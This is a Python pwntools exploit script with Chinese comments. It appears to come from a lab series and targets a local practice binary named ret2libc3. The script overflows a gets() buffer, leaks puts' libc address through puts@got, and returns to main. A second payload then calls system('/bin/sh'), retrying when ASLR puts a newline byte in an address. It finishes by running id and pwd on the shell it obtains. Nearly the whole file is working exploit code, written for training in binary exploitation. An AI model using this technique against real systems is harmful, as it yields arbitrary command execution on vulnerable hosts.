#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2libc3.py —— 第 6 题：没有 system、没有 /bin/sh，先泄露 libc 再打

两次劫持：
  第一段：puts(puts@got) 把 libc 中 puts 的真实地址打到屏幕上，
          然后 ret 回 main，程序重新进入可溢出状态；
  第二段：libc_base = leaked - libc.sym["puts"]，
          再 system("/bin/sh")。

为什么泄露的是 puts@got 而不是 puts@plt：
  puts@plt 是"跳转桩"，第一次调用前它指向 PLT 里的解析代码；
  只有 puts@got 里存的才是解析后被写回的、libc 中的真实地址。

两个工程细节：
  1. 必须先吃掉 vuln 里 `puts(s)` 对输入的**回显**，否则会把回显的前 4 个
     字节当成泄露的地址（第一次尝试就踩了这个坑）。
  2. payload 经 gets 输入，不能含 0x0a；libc 地址带 ASLR，有可能撞上，
     撞了就重开一个进程再来 —— 这也是实战脚本里的标准写法。
"""
import sys
from common_rop import *

banner("[6/6] ret2libc3 —— 泄露 libc 基址后 ret2libc")

BIN = target("ret2libc3")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")
print(f"[*] 有 system   : {'system' in elf.symbols}")
print(f"[*] 有 /bin/sh  : {find_cstr(elf, b'/bin/sh') is not None}")

puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main = elf.symbols["main"]
off = pad(elf, "vuln", "gets")

print(f"[*] puts@plt    = {hx(puts_plt)}")
print(f"[*] puts@got    = {hx(puts_got)}")
print(f"[*] main        = {hx(main)}")
print(f"[*] ebp - s     = {hx(off)}，填充 {off + 4} 字节")

LIBC_PATH = os.environ.get("LAB2A_LIBC", "/lib/i386-linux-gnu/libc.so.6")
libc = ELF(LIBC_PATH, checksec=False)
print(f"[*] 靶机 libc   : {LIBC_PATH}  (puts 偏移 = {hx(libc.symbols['puts'])})")

# 第一段：泄露 puts 的真实地址，然后回到 main
stage1 = b"A" * (off + 4) + p32(puts_plt) + p32(main) + p32(puts_got)
assert b"\x0a" not in stage1, "stage1 含 0x0a"

MAX_TRY = 30
for attempt in range(1, MAX_TRY + 1):
    io = process(BIN)
    io.recvuntil(b"leak libc first.")
    io.recvuntil(b"\n")

    io.send(stage1 + b"\n")
    # vuln 里 puts(s) 会把整条 payload 原样回显，长度正好等于 len(stage1)；
    # 按已知长度精确读取，比 recvuntil/recvline 猜测边界可靠得多。
    io.recvn(len(stage1))
    io.recvn(1)                 # 回显行尾的换行
    puts_addr = u32(io.recvn(4))

    if not (0xF0000000 <= puts_addr <= 0xFFFFFFFF):
        io.close()
        continue

    libc_base = puts_addr - libc.symbols["puts"]
    if libc_base & 0xFFF:        # 基址必然页对齐，不对说明泄露错位
        io.close()
        continue

    system_addr = libc_base + libc.symbols["system"]
    binsh_addr = libc_base + next(libc.search(b"/bin/sh"))

    stage2 = b"A" * (off + 4) + p32(system_addr) + p32(0xDEADBEEF) + p32(binsh_addr)
    if b"\x0a" in stage2:
        print(f"[*] 第 {attempt} 次：libc 地址里撞上 0x0a，换个进程重来")
        io.close()
        continue
    break
else:
    raise SystemExit("[!] 重试次数用尽")

print(f"[*] 尝试次数     = {attempt}")
print(f"[*] leaked puts  = {hx(puts_addr)}")
print(f"[*] libc_base    = {hx(libc_base)}")
print(f"[*] system       = {hx(system_addr)}")
print(f"[*] /bin/sh      = {hx(binsh_addr)}")

io.send(stage2 + b"\n")
time.sleep(0.3)
io.sendline(b"echo === PWNED ===; id; pwd")
time.sleep(0.5)
print(io.recvrepeat(2.0).decode("utf-8", "replace"))

interactive_or_exit(io, sys.argv)
